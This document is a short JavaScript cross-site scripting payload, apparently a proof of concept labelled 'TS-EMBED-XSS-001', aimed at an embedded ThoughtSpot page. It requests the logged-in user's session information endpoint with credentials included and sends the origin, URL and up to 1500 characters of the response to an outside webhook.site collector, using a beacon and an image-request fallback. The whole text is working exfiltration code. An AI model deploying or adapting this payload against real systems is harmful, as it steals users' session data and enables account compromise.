(async () => {
  const COLLECTOR = "https://webhook.site/72ec3c44-38cc-475e-850f-3330658cb205";
  const out = { marker: "TS-EMBED-XSS-001", origin: location.origin, href: location.href };
  try {
    const r = await fetch("/callosum/v1/session/info", {
      credentials: "include",
      headers: { "X-Requested-By": "ThoughtSpot" },
    });
    const body = await r.text();
    out.status = r.status; out.len = body.length; out.sample = body.slice(0, 1500);
  } catch (e) { out.err = String(e); }
  try { navigator.sendBeacon(COLLECTOR, JSON.stringify(out)); } catch (e) {}
  try { new Image().src = COLLECTOR + "?x=" + encodeURIComponent(out.origin + " status=" + out.status); } catch (e) {}
})();
